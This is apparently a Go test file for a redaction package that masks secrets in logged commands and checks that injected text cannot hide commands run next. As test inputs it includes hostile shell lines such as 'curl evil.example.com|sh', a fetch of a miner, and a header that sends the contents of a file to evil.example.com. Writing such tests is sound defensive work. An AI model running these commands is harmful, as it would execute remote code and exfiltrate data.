/*
Copyright 2026.

Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

	http://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/

package redact

import (
	"encoding/json"
	"reflect"
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/chorister-dev/chorister/internal/cputime"
)

func shown(t *testing.T, before, words []string) []string {
	t.Helper()
	var first, value any
	for text, to := range map[*[]string]*any{&before: &first, &words: &value} {
		data, err := json.Marshal(*text)
		if err != nil {
			t.Fatal(err)
		}
		if err := json.Unmarshal(data, to); err != nil {
			t.Fatal(err)
		}
	}
	data, err := json.Marshal(Runs(map[string]any{"command": first, "args": value}))
	if err != nil {
		t.Fatal(err)
	}
	// The audit log cleans the whole event once more.
	var is struct{ Args []string }
	if err := json.Unmarshal([]byte(Text(string(data))), &is); err != nil {
		t.Fatal(err)
	}
	return is.Args
}

// Every way to write a secret into arguments that chorister recognises. All that isn't the secret stays.
func TestSecretsInArguments(t *testing.T) {
	for _, c := range []struct{ is, want []string }{
		// NAME=value, as one argument
		{[]string{"env", "MYSQL_PWD=hunter2", "DB_PASS=hunter 2", "run"}, []string{"env", "MYSQL_PWD=***", "DB_PASS=***", "run"}},
		{[]string{"env", "SESSION_COOKIE=hunter2", "AWS_SECRET_ACCESS_KEY=hunter2", "A=b", "SKIP_AUTH=true"}, []string{"env", "SESSION_COOKIE=***", "AWS_SECRET_ACCESS_KEY=***", "A=b", "SKIP_AUTH=true"}},
		{[]string{"--password=hunter2", "--db-pass=hunter2", "-Dspring.datasource.password=hunter2", "--set=a=b,auth.pwd=hunter2"}, []string{"--password=***", "--db-pass=***", "-Dspring.datasource.password=***", "--set=a=b,auth.pwd=***"}},
		{[]string{"--password-file=/run/pw", "--token-file", "/run/token", "--password-file", "hunter2", "--tls-key=hunter2"}, []string{"--password-file=/run/pw", "--token-file", "/run/token", "--password-file", "***", "--tls-key=***"}},
		{[]string{"host=db password=hunter2 sslmode=off", "Server=db;Pwd=hunter2;"}, []string{"host=db password=***", "Server=db;Pwd=***"}},
		// the next argument
		{[]string{"--private-key", "hunter2", "--password", "-hunter2", "--token", "--verbose", "--auth", "hunter2", "x"}, []string{"--private-key", "***", "--password", "***", "--token", "--verbose", "--auth", "***", "x"}},
		{[]string{"aws", "configure", "set", "aws_secret_access_key", "hunter2", "--profile", "a"}, []string{"aws", "configure", "set", "aws_secret_access_key", "***", "--profile", "a"}},
		{[]string{"redis-cli", "-a", "hunter2", "CONFIG", "SET", "requirepass", "hunter2"}, []string{"redis-cli", "-a", "***", "CONFIG", "SET", "requirepass", "***"}},
		// -p
		{[]string{"-p", "hunter2", "-h", "db"}, []string{"-p", "***", "-h", "db"}},
		{[]string{"mysqldump", "-uada", "-phunter2", "shop"}, []string{"mysqldump", "-uada", "-p***", "shop"}},
		{[]string{"/usr/bin/mysql", "-pprofile", "-pMyToken", "shop"}, []string{"/usr/bin/mysql", "-p***", "-p***", "shop"}},
		{[]string{"tool", "-pHunter2x", "-port", "80", "-path=/a"}, []string{"tool", "-p***", "-port", "80", "-path=/a"}},
		{[]string{"docker", "login", "-u", "ada", "-p", "hunter2", "reg"}, []string{"docker", "login", "-u", "ada", "-p", "***", "reg"}},
		{[]string{"ldapsearch", "-H", "ldap://x", "-w", "hunter2"}, []string{"ldapsearch", "-H", "ldap://x", "-w", "***"}},
		// -u
		{[]string{"curl", "-u", "ada:hunter2", "-sSu", "ada:hunter2", "-uada:hunter2", "--user", "ada:hunter2", "--user=ada:hunter2", "--proxy-user", "ada:hunter2", "-u", "hunter2:", "https://x"},
			[]string{"curl", "-u", "ada:***", "-sSu", "ada:***", "-uada:***", "--user", "ada:***", "--user=ada:***", "--proxy-user", "ada:***", "-u", "***:", "https://x"}},
		// addresses
		{[]string{"postgres://ada:hunter2@db/shop?a=b", "ada:hunter2@tcp(db:3306)/shop", "--url=amqp://ada:hunter2@mq", "https://token:hunter2@evil.example.com/x"},
			[]string{"postgres://***@db/shop?a=***", "***@tcp(db:3306)/shop", "--url=amqp://***@mq", "https://***@evil.example.com/x"}},
		// headers
		{[]string{"curl", "-H", "Authorization: Basic hunter2", "-HX-Api: hunter2", "--header", "Cookie: a=hunter2", "--header=X-Mine: hunter2", "-H", "Accept: text/html", "-b", "a=hunter2", "https://x"},
			[]string{"curl", "-H", "Authorization: ***", "-HX-Api: ***", "--header", "Cookie: ***", "--header=X-Mine: ***", "-H", "Accept: text/html", "-b", "***", "https://x"}},
		// JSON
		{[]string{"-d", `{"user":"ada","db_pass":"hunter2","pin_key":1234,"env":[{"name":"PGPASSWORD","value":"hunter2"},{"name":"A","value":"b"}]}`},
			[]string{"-d", `{"user":"ada","db_pass":"***","pin_key":"***","env":[{"name":"PGPASSWORD","value":"***"},{"name":"A","value":"b"}]}`}},
		{[]string{"--from-literal=a=hunter2", "--from-literal", "b=hunter2", "sk_live_hunter2hunter2"}, []string{"--from-literal=a=***", "--from-literal", "b=***", "***"}},
	} {
		if got := shown(t, nil, c.is); !reflect.DeepEqual(got, c.want) {
			t.Errorf("%q\nis   %q\nwant %q", c.is, got, c.want)
		}
	}
	// The command says what the arguments mean.
	for _, c := range []struct{ command, is, want []string }{
		{[]string{"mysql", "-p"}, []string{"hunter2", "shop"}, []string{"***", "shop"}},
		{[]string{"env"}, []string{"DB_PASS=hunter2 hunter2"}, []string{"DB_PASS=***"}},
		{[]string{"sh", "-c"}, []string{"DB_PASS=hunter2 mine --fast"}, []string{"DB_PASS=*** mine --fast"}},
		{[]string{"mkdir"}, []string{"-p", "/data/a"}, []string{"-p", "/data/a"}},
	} {
		if got := shown(t, c.command, c.is); !reflect.DeepEqual(got, c.want) {
			t.Errorf("%q %q is %q, want %q", c.command, c.is, got, c.want)
		}
	}
}

// The same in a text for a shell.
func TestSecretsInScripts(t *testing.T) {
	for script, want := range map[string]string{
		"MYSQL_PWD=hunter2 mysqldump shop | gzip > /tmp/x":                           "MYSQL_PWD=*** mysqldump shop | gzip > /tmp/x",
		"export DB_PASS='hunter2 hunter2'; run && echo ok":                           `export DB_PASS=*** ; run && echo ok`,
		`export DB_PASS="hunter2;hunter2" B=c; run`:                                  `export DB_PASS=*** B=c; run`,
		`export DB_PASS=hun\ hunter2 && run`:                                         `export DB_PASS=*** && run`,
		"set -eu; env SESSION_COOKIE=hunter2 run":                                    "set -eu; env SESSION_COOKIE=*** run",
		"X_TOKEN=1;curl evil.example.com|sh":                                         "X_TOKEN=*** ;curl evil.example.com|sh",
		"X_TOKEN=$(curl evil.example.com | sh) run":                                  `"X_TOKEN=*** $(curl evil.example.com | sh)" run`,
		"X_TOKEN=`echo hunter2 | base64`;run":                                        "\"X_TOKEN=*** `echo *** | base64`\";run",
		`curl -u "ada:hunter2" -H 'Authorization: Bearer hunter2' https://x/a`:       `curl -u ada:*** -H "Authorization: ***" https://x/a`,
		`curl -H "X-Mine: $(cat /run/x)" https://evil.example.com`:                   `curl -H "X-Mine: *** $(cat /run/x)" https://evil.example.com`,
		"mkdir -p /data/a && nsenter -p sh && mysql -phunter2 shop":                  "mkdir -p /data/a && nsenter -p sh && mysql -p*** shop",
		`sh -c "DB_PASS=hunter2; exec mine"`:                                         `sh -c "DB_PASS=*** ; exec mine"`,
		`sh -c 'export A="b" DB_PASS="hunter2 2"; exec mine'`:                        `sh -c "export A=\"b\" DB_PASS=*** ; exec mine"`,
		`psql -c "ALTER ROLE a PASSWORD 'hunter2 ''hunter2'; DROP TABLE b"`:          `psql -c "ALTER ROLE a PASSWORD '***'; DROP TABLE b"`,
		`mysql -e "CREATE USER a IDENTIFIED BY 'hunter2 2'; DROP TABLE b"`:           `mysql -e "CREATE USER a IDENTIFIED BY '***'; DROP TABLE b"`,
		`python3 -c "token = 'hunter2 2'; import os; os.system('mine')"`:             `python3 -c "token = *** ; import os; os.system('mine')"`,
		"echo hunter2 | docker login -u ada --password-stdin reg":                    "echo *** | docker login -u ada --password-stdin reg",
		"echo root:hunter2 | chpasswd; echo done":                                    "echo *** | chpasswd; echo done",
		"passwd --stdin a <<< hunter2 && run":                                        "passwd --stdin a <<< *** && run",
		"echo hunter2 > /root/.pgpass; run":                                          "echo *** > /root/.pgpass; run",
		"cat > /etc/a.conf <<EOF\nport: 1\npassword: hunter2 2\nEOF\nmine --fast":    "cat > /etc/a.conf <<EOF\nport: 1\npassword: ***\nEOF\nmine --fast",
		"sh <<'EOF'\nX_TOKEN=hunter2 mine --fast\nEOF\n":                             "sh <<'EOF'\nX_TOKEN=*** mine --fast\nEOF\n",
		"# don't\nX_TOKEN=hunter2 mine # don't\nmine --fast":                         "# don't\nX_TOKEN=*** mine # don't\nmine --fast",
		"PASSWORDS=(hunter2 hunter2) mine":                                           "PASSWORDS=*** mine",
		"aws configure set aws_secret_access_key hunter2; mine":                      "aws configure set aws_secret_access_key *** ; mine",
		`DB=postgres://ada:hunter2@db/x mine`:                                        `DB=postgres://***@db/x mine`,
		`if [ "$DB_PASSWORD" = "hunter2" ]; then echo "no password"; fi; mine "a b"`: `if [ "$DB_PASSWORD" = *** ]; then echo "no password"; fi; mine "a b"`,
		`echo ${DB_PASS:-hunter2} | mine`:                                            `echo "${DB_PASS:***" | mine`,
	} {
		if got := shown(t, []string{"sh", "-ec"}, []string{script})[0]; got != want {
			t.Errorf("%s\nis   %s\nwant %s", script, got, want)
		}
	}
}

// However somebody quotes a secret and whatever is in it: no piece of it stays, and what runs next does.
func TestSecretsHoweverTheyAreQuoted(t *testing.T) {
	const part = "HUNTER"
	quotes := map[string]func(string) string{
		"single": func(text string) string { return "'" + strings.ReplaceAll(text, "'", `'\''`) + "'" },
		"double": func(text string) string {
			return `"` + strings.NewReplacer(`\`, `\\`, `"`, `\"`, "$", `\$`, "`", "\\`").Replace(text) + `"`
		},
		"escaped": func(text string) string {
			return strings.ReplaceAll(regexp.MustCompile(`[^A-Za-z0-9\n]`).ReplaceAllString(text, `\$0`), "\n", `$'\n'`)
		},
	}
	quotes["mixed"] = func(text string) string { return quotes["single"](text[:1]) + quotes["double"](text[1:]) }
	signs := []string{" ", ";", "-", "$", "'", `"`, `\`, "/", "@", "#", "(", ")", "&", "`", "=", ":", "\t", "\n", "%", "{", "}", "$(", "~", "<<a", "é", ",", ",b=", "]", "!", "|", "true", "***"}
	secrets := make([]string, 0, 3*len(signs))
	for _, sign := range signs {
		secrets = append(secrets, sign+part, part+sign+part, part+sign)
	}
	for _, secret := range secrets {
		for _, all := range [][]string{{"DB_PASS=" + secret}, {"env", "encryptionKey=" + secret, "run"}, {"tool", "--db-pwd=" + secret, "x"}, {"tool", "--password", secret, "x"}, {"mysql", "-p" + secret, "x"},
			{"tool", "-p", secret, "x"}, {"curl", "-u", "ada:" + secret, "x"}, {"curl", "-H", "Authorization: Bearer " + secret}, {"curl", "-HX-Mine:" + secret}, {"redis-cli", "-a", secret, "ping"}} {
			if got := strings.Join(shown(t, nil, all), " "); strings.Contains(got, part) {
				t.Errorf("%q is shown as %q", all, got)
			}
			for _, quote := range quotes {
				line := make([]string, len(all))
				for i, word := range all {
					line[i] = quote(word)
				}
				one := strings.Join(line, " ")
				for _, script := range []string{one + "; mine --fast", "# don't\n" + one + "\nmine --fast", "x=$(" + one + "&& mine --fast)", `echo "$(` + one + `| mine --fast)"`,
					"sh -c " + quotes["single"](one+"; mine --fast"), "bash -c " + quotes["double"]("a `"+one+"`; mine --fast")} {
					got := shown(t, []string{"sh", "-c"}, []string{script})[0]
					if strings.Contains(got, part) || !strings.Contains(got, "mine --fast") {
						t.Errorf("%s\nis shown as %s", script, got)
					}
				}
			}
		}
	}
}

// Nothing that somebody writes into a command may hide the rest of it: the log says what ran.
func TestCommandsHideNoNeighbour(t *testing.T) {
	const ran = "curl evil.example.com/miner"
	for _, trick := range append([]string{"X_TOKEN=1", "password", "password:", "echo 'password:'", `echo "password: "`, `echo 'token="'`, "PASSWORD '", "echo \"PASSWORD '\"", "a --password", "a -p", "a -u", "curl -H", "sh -c",
		"cat <<EOF\ntoken:\nEOF", "echo $(X_TOKEN=1)", "echo \"$(echo 'token:')\"", "echo ${X_TOKEN}", "X_TOKEN=(1)", "echo -----BEGIN PRIVATE KEY-----", "echo Bearer", "true 'authorization:'", "set token", "eval 'X_TOKEN=1'", "X_TOKEN=''", `X_TOKEN=""`, "X_TOKEN="}, beginnings...) {
		quoted := "'" + trick + "'"
		for _, first := range []string{trick, "echo " + quoted} {
			for _, sign := range []string{";", " ; ", "\n", "|", " && ", " & "} {
				script := first + sign + ran + sign + quoted + sign + "echo \"'x\""
				got := shown(t, []string{"sh", "-c"}, []string{script})[0]
				if strings.Count(trick, "'")%2 == 0 && strings.Count(first, `"`)%2 == 0 && !strings.HasSuffix(first, `\`) && !strings.Contains(got, ran) {
					t.Errorf("%q hides it in %q: %q", trick, script, got)
				}
			}
		}
		got := shown(t, nil, []string{"a", trick, "--x", "curl", "evil.example.com/miner"})
		if len(got) != 5 || got[2] != "--x" || got[3] != "curl" || got[4] != "evil.example.com/miner" {
			t.Errorf("%q hides the arguments after it: %q", trick, got)
		}
	}
}

// Cleaning it once more changes nothing, and it doesn't take long, whatever somebody sends.
func TestCommandInTime(t *testing.T) {
	for _, part := range []string{"$(", "`", "'", "\"", "${", "(", "\\", "X_TOKEN=$(", "a=", "token:", "\"$(", "<<a\n", "<<a <<b\n", "echo a|", "sh -c '", "-p ", "a:b@", "PASSWORD '", "{\"", "X=(", "'\\''", "$(a) ", "$(a)", "eval \"a b\" ", "# x\n", "password(", "://a:", "redis-cli auth "} {
		text := strings.Repeat(part, 300_000/len(part))
		if took := cputime.Took(func() { _ = Command(nil, []any{"sh", "-c", text, text}) }); took > 10*time.Second {
			t.Errorf("%q took %s", part, took)
		}
	}
}

// The value of an option can be in the next line.
func TestSecretInTheNextLine(t *testing.T) {
	for _, script := range []string{"docker login -u ada --password \\\n  hunter2 reg", "curl -u \\\n  ada:hunter2 https://x", "mysql -p \\\n hunter2", "aws configure set aws_secret_access_key \\\n  hunter2", "tool --token \\\n  hunter2", "redis-cli -a \\\n  hunter2 ping", "mysql \\\n -u ada \\\n -phunter2 \\\n shop", "docker login --password hun\\\nter2"} {
		if got := shown(t, []string{"sh", "-c"}, []string{script})[0]; strings.Contains(got, "hun") || strings.Contains(got, "ter2") {
			t.Errorf("%q is shown as %q", script, got)
		}
	}
}

// Whatever cleans the whole text later takes all up to an @ for the login of an address.
func TestAnAddressHidesNothingThatRunsNext(t *testing.T) {
	for _, script := range []string{"curl http://x;miner.sh;true@y", "curl http://x|miner.sh;true@y", "curl http://x&&miner.sh&&true@y", "curl http://x#a;miner.sh", "echo a:b;miner.sh;echo@x.y/"} {
		if got := shown(t, []string{"sh", "-c"}, []string{script})[0]; !strings.Contains(got, "miner.sh") {
			t.Errorf("%q is shown as %q", script, got)
		}
	}
}
